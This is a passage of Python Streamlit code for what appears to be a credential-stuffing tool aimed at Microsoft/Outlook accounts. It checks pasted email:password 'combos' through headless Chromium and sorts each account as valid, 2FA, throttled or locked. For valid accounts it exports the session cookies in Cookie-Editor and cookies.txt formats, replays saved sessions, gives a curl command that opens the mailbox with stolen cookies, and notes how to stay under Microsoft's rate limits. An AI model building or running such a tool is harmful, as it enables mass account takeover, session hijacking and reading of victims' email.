          "key": len(ms_web.key_cookies(r.get("cookies")))}
         for r in _rows],
        width="stretch", height=280, hide_index=True)

    _th = [r for r in _rows if r.get("status") == "throttle"]
    if _th:
        st.warning("%d account(s) were THROTTLED - too many attempts, not a "
                   "password verdict. Let the account rest, then re-run it alone "
                   "on one worker." % len(_th))
    _v = [r for r in _rows if r.get("status") == "valid"]
    if _v:
        st.success("%d valid session(s). Download them in section 7." % len(_v))
    _e = [r for r in _rows if r.get("status") in ("error", "unknown")]
    if _e:
        with st.expander("\u26a0 %d account(s) did not resolve" % len(_e)):
            st.caption("An `error` is a transport, timeout, browser or proxy "
                       "problem - not a fact about the account.")
            for r in _e[:40]:
                st.caption("`%s` - %s" % (r.get("email"), r.get("detail")))

    st.download_button("\u2b07 Download the whole run as JSON",
                       data=json.dumps(
                           [{k: v for k, v in r.items() if k != "storage_state"}
                            for r in _rows], indent=2).encode("utf-8"),
                       file_name="ms_web_%s.json"
                                 % datetime.now().strftime("%Y%m%d_%H%M%S"),
                       mime="application/json", width="stretch")
else:
    st.caption("Nothing yet. Paste combos and press Check accounts.")
# @@END 014 RESULTS

# @@BLOCK 015 DOWNLOADS deps=014
_v = [r for r in _rows if r.get("status") == "valid"]

if _v:
    st.markdown("### 7. Session downloads")
    st.caption("Cookie-Editor: Import -> paste the JSON -> Save -> reload. The "
               "Netscape file is for curl/wget. `storage_state.json` needs a live "
               "re-run after a reload, because it is not persisted.")

    for _i, _r in enumerate(_v):
        _email = _r.get("email") or "acct"
        with st.expander(_email, expanded=_i == 0):
            _c1, _c2, _c3 = st.columns(3)
            with _c1:
                st.download_button(
                    "Cookie-Editor JSON",
                    data=json.dumps(ms_web.to_cookie_editor(_r.get("cookies")),
                                    indent=2).encode("utf-8"),
                    file_name="%s_cookie_editor.json" % ms_web._slug(_email),
                    mime="application/json", key="ce_%d" % _i, width="stretch")
            with _c2:
                st.download_button(
                    "Netscape cookies.txt",
                    data=ms_web.to_netscape(_r.get("cookies")).encode("utf-8"),
                    file_name="%s_cookies.txt" % ms_web._slug(_email),
                    mime="text/plain", key="ns_%d" % _i, width="stretch")
            with _c3:
                _state = _r.get("storage_state")
                st.download_button(
                    "storage_state.json",
                    data=json.dumps(_state or {}, indent=2).encode("utf-8"),
                    file_name="%s_storage_state.json" % ms_web._slug(_email),
                    mime="application/json", key="ss_%d" % _i,
                    disabled=not _state, width="stretch")

            _key = ms_web.key_cookies(_r.get("cookies"))
            st.caption("Key cookies carried: %s"
                       % (", ".join(sorted(c.get("name") or "" for c in _key))
                          or "none"))
            with st.expander("Preview (values are sensitive)"):
                st.json(ms_web.to_cookie_editor(_key or _r.get("cookies")[:20]))
# @@END 015 DOWNLOADS

# @@BLOCK 016 SESSION_REUSE deps=015
st.markdown("---")
st.markdown("### 8. Prove a saved session still works")
st.caption("Re-injects one `storage_state.json` into a fresh context and opens the "
           "mailbox. This is the honest test of an export.")

_uploads = st.file_uploader("storage_state.json", type=["json"],
                            key="_mw_state_upload", accept_multiple_files=False)
if _uploads is not None and st.button("Test this session", width="stretch"):
    try:
        _loaded = json.loads(_uploads.getvalue().decode("utf-8"))
    except Exception as _exc:
        _loaded = {}
        st.error("That file is not JSON: %s" % _exc)
    if _loaded:
        _tlog = st.empty()
        _buf = []

        def _tt(level, msg):
            _buf.append("%s  [%s]  %s" % (datetime.now().strftime("%H:%M:%S"),
                                          level, msg))
            try:
                _tlog.code("\n".join(_buf[-40:]), language="text")
            except Exception:
                pass

        with st.spinner("opening the mailbox"):
            _ok, _why = ms_web.test_session(_loaded, mode=_mode, trace=_tt)
        if _ok:
            st.success("Session is alive - %s." % _why)
        else:
            st.error("Session did not work - %s." % _why)
        _ledger("ms-web test", _why)
# @@END 016 SESSION_REUSE

# @@BLOCK 017 NOTES deps=016
st.markdown("---")
with st.expander("\u2139 What each verdict means, and what it does not"):
    st.markdown(
        "| verdict | meaning |\n| --- | --- |\n"
        "| **valid** | password accepted **and** the mailbox opened and held a "
        "signed-in marker. Cookies exported. |\n"
        "| **2FA** | password accepted and a **real** second factor is demanded. "
        "The mailbox did not open, so the password is proven and the factor is "
        "not. |\n"
        "| **invalid** | password refused on **two independent attempts**. |\n"
        "| **throttled** | *We can't sign you in - too many times*. A rate limit, "
        "not a verdict on the password. Never retried, never proved on a mailbox. "
        "Let it rest, then re-run it alone. |\n"
        "| **locked** | locked, suspended, blocked, or unusual-activity. |\n"
        "| **error** | transport, timeout, browser or proxy. Not an account "
        "fact - read the trace, then re-run. |\n\n"
        "**A rejection is retried once, on a fresh page load.** One refusal is "
        "not a verdict. The detail says `(confirmed on 2 attempts)` when both "
        "refused.\n\n"
        "**A passkey failure is not a wrong password.** *We couldn't sign you in* "
        "with a **Try again** button, or *Face, fingerprint, PIN or security key*, "
        "is the passkey being refused. The flow takes the escape and re-enters the "
        "password itself, up to twice.\n\n"
        "**A throttle is not a wrong password either.** *You've used an incorrect "
        "account or password too many times* contains the bare word \"incorrect\" "
        "and used to be read as a rejection. Six accounts on one password from one "
        "IP in fifteen minutes will trip it.\n\n"
        "**A microsoft.com bounce is not a mailbox.** When OWA's silent auth "
        "answers *interaction_required* the tab lands on a marketing page. Named, "
        "retried once, failed fast.\n\n"
        "**\"Recovery nudge\" is not 2FA.** *Help us protect your account* and "
        "*Is your security info still accurate?* appear after a correct password "
        "and the mailbox opens straight through them.\n\n"
        "**How to confirm a valid session independently of this page.** Take the "
        "`_cookies.txt` file and run:\n\n"
        "```\ncurl -s -b cookies.txt -A \"Mozilla/5.0 (Windows NT 10.0; Win64; "
        "x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36\" "
        "https://outlook.live.com/mail/0/ | head -c 400\n```\n\n"
        "A signed-in response carries no `login.live.com` redirect. The cookies "
        "that prove it are `__Host-MSAAUTH` and `amsc`; `MUID` is only a device id."
    )
# @@END 017 NOTES

# @@BLOCK 018 INSPECTOR deps=017
st.markdown("---")
st.markdown("### 9. Inspector (debug mode)")
st.caption("A headless DevTools that runs DURING a normal batch, off unless you "
           "switch it on. It records the streams you pick and screenshots only "
           "the statuses you tick. Each account gets its own bundle, zipped.")

_dbg_on = st.toggle("Debug / inspector mode", key="_mw_debug",
                    value=bool(st.session_state.get("_mw_debug", False)),
                    help="Attaches a recorder to every account in the run.")

if _dbg_on:
    _cap_saved = st.session_state.get("_mw_dbg_capture")
    _dbg_capture = st.multiselect(
        "What to capture", list(ms_web.CAPTURES), key="_mw_dbg_capture",
        default=_cap_saved if isinstance(_cap_saved, list)
        else [c for c in ms_web.DEFAULT_CAPTURES],
        help="Console and network are the cheap, high-value two; elements adds "
             "the DOM snapshot and the click map. Sources and resources cost a "
             "page walk on every checkpoint.")

    _shots_saved = st.session_state.get("_mw_dbg_shots")
    _dbg_shots = st.multiselect(
        "Take screenshots for", list(ms_web.STATUSES), key="_mw_dbg_shots",
        default=_shots_saved if isinstance(_shots_saved, list)
        else [s for s in ms_web.DEFAULT_SHOT_STATUSES],
        help="Only accounts that END in a ticked status keep their screenshots. "
             "Tick none and the screenshot path is never touched.")

    _d1, _d2 = st.columns([0.5, 0.5])
    with _d1:
        st.number_input("Max screenshots per account", 1, 24,
                        key="_mw_dbg_shots_max",
                        value=int(st.session_state.get("_mw_dbg_shots_max") or 10))
    with _d2:
        st.caption("**%d** capture stream(s), screenshots for **%d** status(es)."
                   % (len(st.session_state.get("_mw_dbg_capture") or []),
                      len(st.session_state.get("_mw_dbg_shots") or [])))

    _dbg_only = st.text_area(
        "Only these accounts (blank = every account in the run)", height=80,
        key="_mw_dbg_only", value=st.session_state.get("_mw_dbg_only", ""),
        placeholder="someone@outlook.com")
    st.caption("Bundles land in `debug/<account>/` under your own prefix.")

    with st.expander("Single-account run with a click replay"):
        _dbg_combo = st.text_input("One combo", key="_mw_dbg_combo",
                                   value=st.session_state.get("_mw_dbg_combo", ""),
                                   placeholder="someone@outlook.com:Password1")
        _dbg_click = st.text_input(
            "Click after the run (blank = none)", key="_mw_dbg_click",
            value=st.session_state.get("_mw_dbg_click", ""),
            placeholder="7   or   #idSIButton9",
            help="An index from the last click map, or any CSS/Playwright "
                 "selector. The click is re-captured and the mailbox re-proved.")
        if st.button("\U0001f50e Run the inspector on this one", width="stretch",
                     disabled=not _dbg_combo or not _ready):
            _parts = (_dbg_combo or "").split(":", 1)
            if len(_parts) != 2 or not _parts[0].strip() or not _parts[1]:
                st.error("The combo needs `email:password`.")
            else:
                _dbg_email = _parts[0].strip()
                _dbg_dir = os.path.join(_debug_root(), ms_web._slug(_dbg_email))
                _buf = []
                _tlog = st.empty()

                def _dt(level, msg):
                    _buf.append("%s  [%s]  %s"
                                % (datetime.now().strftime("%H:%M:%S"), level, msg))
                    if len(_buf) % 4 == 0:
                        try:
                            _tlog.code("\n".join(_buf[-40:]), language="text")
                        except Exception:
                            pass

                with st.spinner("inspecting - about a minute"):
                    _out = ms_web.inspect_one(
                        _dbg_email, _parts[1], proxy=None, mode=_mode,
                        out_dir=_dbg_dir, trace=_dt,
                        click=(_dbg_click or "").strip(),
                        max_shots=int(st.session_state.get("_mw_dbg_shots_max")
                                      or 10),
                        capture=st.session_state.get("_mw_dbg_capture") or (),
                        shot_statuses=st.session_state.get("_mw_dbg_shots") or ())
                try:
                    _tlog.code("\n".join(_buf[-60:]), language="text")
                except Exception:
                    pass
                st.session_state[_INSPECT_KEY] = _out
                _ledger("ms-web inspect", "%s -> %s"
                        % (_dbg_email, _out.get("status")))
                if _out.get("error"):
                    st.error(_out["error"])
                else:
                    st.success("Done: **%s** - %s. %d shot(s) kept of %d taken."
                               % (_out.get("status"), _out.get("detail"),
                                  _out.get("shots") or 0,
                                  _out.get("captured") or 0))

    st.markdown("#### Bundles")
    _bundles = []
    for _r in (st.session_state.get(_RESULTS_KEY) or []):
        if _r.get("inspect"):
            _bundles.append((_r.get("email"), _r.get("inspect"),
                             _r.get("status")))
    _single = st.session_state.get(_INSPECT_KEY)
    if _single and _single.get("dir"):
        _bundles.insert(0, (_single.get("email"), _single.get("dir"),
                            _single.get("status")))

    if not _bundles:
        st.caption("No bundle yet. Run a batch with this on, or use the single "
                   "run above.")
    for _b_email, _b_dir, _b_status in _bundles[:40]:
        _zip_bytes, _zip_note = ms_web.zip_bundle(_b_dir)
        with st.expander("%s - %s" % (_b_email, _b_status),
                         expanded=(_b_email == (_single or {}).get("email"))):
            st.caption("`%s`" % _b_dir)
            if _zip_bytes:
                st.download_button(
                    "\u2b07 Download this bundle (zip)", data=_zip_bytes,
                    file_name="inspect_%s.zip" % ms_web._slug(_b_email),
                    mime="application/zip", key="zip_%s" % ms_web._slug(_b_email),
                    width="stretch")
            else:
                st.caption("Could not zip: %s" % _zip_note)

            _all = sorted(os.listdir(_b_dir)) if os.path.isdir(_b_dir) else []
            _maps = [n for n in _all if n.startswith("clickmap_")]

            def _read(_name, _cap=120000):
                try:
                    with open(os.path.join(_b_dir, _name), encoding="utf-8",
                              errors="ignore") as _fh:
                        return _fh.read(_cap)
                except Exception:
                    return ""

            if _maps:
                try:
                    _map_rows = json.loads(_read(_maps[-1], 400000) or "[]")
                except Exception:
                    _map_rows = []
                st.markdown("**Click map** - last checkpoint, %d control(s)."
                            % len(_map_rows))
                if _map_rows:
                    st.dataframe(_map_rows, width="stretch", height=220,
                                 hide_index=True)

            for _sn in [n for n in _all if n.startswith("shot_")]:
                try:
                    with open(os.path.join(_b_dir, _sn), "rb") as _fh:
                        st.image(_fh.read(), caption=_sn)
                except Exception:
                    continue

            _cc1, _cc2 = st.columns(2)
            with _cc1:
                st.markdown("**Console**")
                st.code(_read("console.jsonl") or "not captured", language="text")
            with _cc2:
                st.markdown("**Notes**")
                st.code(_read("notes.log") or "empty", language="text")
            with st.expander("Network"):
                st.code(_read("network.jsonl") or "not captured", language="text")
            with st.expander("Sources and resources"):
                st.code(_read("sources.json") or "not captured", language="json")
                st.code(_read("resources.json") or "not captured", language="json")
            with st.expander("DOM snapshots"):
                for _hn in [n for n in _all if n.startswith("elements_")]:
                    st.download_button(_hn, data=_read(_hn).encode("utf-8"),
                                       file_name=_hn, mime="text/html",
                                       key="dom_%s_%s" % (ms_web._slug(_b_email),
                                                          _hn),
                                       width="stretch")
# @@END 018 INSPECTOR

# @@BLOCK 019 FOOTER deps=018
_save_state()

st.markdown("---")
st.markdown("### 10. Saved state")
st.caption("Everything here is kept under your own prefix and survives a reload "
           "or a refresh. Clear only what you mean to.")
_c1, _c2, _c3, _c4, _c5, _c6 = st.columns(6)
with _c1:
    if st.button("Combos", width="stretch"):
        _clear("combos")
        st.rerun()
with _c2:
    if st.button("Proxies", width="stretch"):
        _clear("proxies")
        st.rerun()
with _c3:
    if st.button("Settings", width="stretch"):
        _clear("settings")
        st.rerun()
with _c4:
    if st.button("Inspector", width="stretch"):
        _clear("inspector")
        st.rerun()
with _c5:
    if st.button("Results", width="stretch"):
        _clear("results")
        st.rerun()
with _c6:
    if st.button("EVERYTHING", width="stretch", type="primary"):
        _clear("all")
        st.rerun()

st.markdown("---")
_f1, _f2, _f3 = st.columns(3)
with _f1:
    try:
        st.page_link("app.py", label="\u26a1 Checker", width="stretch")
    except Exception:
        st.caption("Checker lives at app.py")
with _f2:
    try:
        st.page_link("pages/3_Mailbox_Reader.py", label="\U0001f4ec Mailbox Reader",
                     width="stretch")
    except Exception:
        st.caption("Reader lives at pages/3_Mailbox_Reader.py")
with _f3:
    try:
        st.page_link("pages/11_Admin.py", label="\U0001f6e0 Page Control",
                     width="stretch")
    except Exception:
        st.caption("Page Control lives at pages/11_Admin.py")

st.caption("Headless Chromium via Playwright. Nothing is written for an account "
           "that does not come back valid, and nothing leaves your own prefix.")
# @@END 019 FOOTER
# @@EOF
